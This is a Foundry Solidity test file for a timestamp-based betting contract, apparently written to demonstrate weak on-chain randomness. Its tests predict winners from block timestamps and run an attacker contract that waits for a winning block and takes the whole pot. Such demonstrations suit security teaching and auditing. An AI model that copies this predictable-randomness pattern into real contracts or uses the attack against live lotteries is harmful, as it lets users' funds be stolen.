// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test, console} from "forge-std/Test.sol";
import {MockV3Aggregator} from "@chainlink/contracts/src/v0.8/tests/MockV3Aggregator.sol";
import {BettingBase} from "../src/BettingBase.sol";
import {TimestampBetting} from "../src/TimestampBetting.sol";
import {TimestampAttacker} from "../src/TimestampAttacker.sol";

contract TimestampBettingTest is Test {
    uint256 constant GENESIS = 1_606_824_023; // genesis time of the Ethereum Beacon Chain
    uint256 constant SLOT = 12; // seconds per slot

    MockV3Aggregator feed;
    TimestampBetting betting;

    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol");
    address dave = makeAddr("dave");
    address mallory = makeAddr("mallory");

    function setUp() public {
        vm.warp(GENESIS + 10_000_000 * SLOT); // a timestamp that falls on a slot boundary
        feed = new MockV3Aggregator(8, 2000e8);
        betting = new TimestampBetting(address(feed), 10e18, 1 days);

        address[4] memory honest = [alice, bob, carol, dave];
        for (uint256 i; i < honest.length; ++i) {
            vm.deal(honest[i], 1 ether);
            uint256 price = betting.ticketPriceWei();
            vm.prank(honest[i]);
            betting.enter{value: price}();
        }
        vm.deal(mallory, 1 ether);
    }

    /// Castigatorul poate fi calculat inainte de apelul drawWinner
    function test_OutcomeIsPredictable() public {
        vm.warp(betting.roundEnd());

        address[] memory players = betting.getPlayers();
        uint256 r = uint256(keccak256(abi.encodePacked(block.timestamp, players.length)));
        address predicted = players[r % players.length];

        betting.drawWinner();
        assertEq(betting.lastWinner(), predicted);
    }

    /// Timestamp-ul fiecarui slot viitor este cunoscut: genesis plus 12 secunde per slot
    /// Castigatorul urmatoarelor 10 sloturi poate fi calculat fara tranzactie
    function test_FutureOutcomesAreKnown() public view {
        address[] memory players = betting.getPlayers();
        uint256 end = betting.roundEnd();
        for (uint256 slot; slot < 10; ++slot) {
            uint256 ts = end + slot * SLOT;
            uint256 r = uint256(keccak256(abi.encodePacked(ts, players.length)));
            console.log("timestamp %s -> winner index %s", ts, r % players.length);
        }
    }

    /// Mallory cumpara un singur bilet din cinci si castiga tot potul
    function test_AttackerWinsByChoosingTheBlock() public {
        vm.startPrank(mallory);
        TimestampAttacker attacker = new TimestampAttacker(betting);
        attacker.buyTicket{value: betting.ticketPriceWei()}();
        vm.stopPrank();

        uint256 pot = betting.pot();
        uint256 malloryBefore = mallory.balance;
        uint256 end = betting.roundEnd();

        bool won;
        uint256 attempts;
        for (uint256 slot; slot < 100 && !won; ++slot) {
            vm.warp(end + slot * SLOT); // one attempt per block
            attempts++;
            vm.prank(mallory);
            try attacker.attack() {
                won = true;
            } catch {}
        }

        console.log("blocks waited:", attempts);
        assertTrue(won, "attack failed");
        assertEq(betting.lastWinner(), address(attacker));
        assertEq(mallory.balance, malloryBefore + pot);
        assertEq(address(betting).balance, 0);
    }

    /// Incercarea esuata da revert si nu modifica starea contractului
    function test_FailedAttemptChangesNothing() public {
        vm.startPrank(mallory);
        TimestampAttacker attacker = new TimestampAttacker(betting);
        attacker.buyTicket{value: betting.ticketPriceWei()}();
        vm.stopPrank();

        uint256 end = betting.roundEnd();
        for (uint256 slot; slot < 100; ++slot) {
            vm.warp(end + slot * SLOT);
            if (attacker.predictedWinner() != address(attacker)) {
                vm.prank(mallory);
                vm.expectRevert(bytes("Not a winning block"));
                attacker.attack();
                assertEq(uint256(betting.state()), uint256(BettingBase.State.Open));
                assertEq(betting.round(), 1);
                return;
            }
        }
        fail();
    }

    function test_NewRoundStartsAfterDraw() public {
        vm.warp(betting.roundEnd());
        betting.drawWinner();
        assertEq(betting.round(), 2);
        assertEq(betting.numPlayers(), 0);
        assertEq(betting.pot(), 0);
        assertEq(address(betting).balance, betting.totalOwed());
    }
}
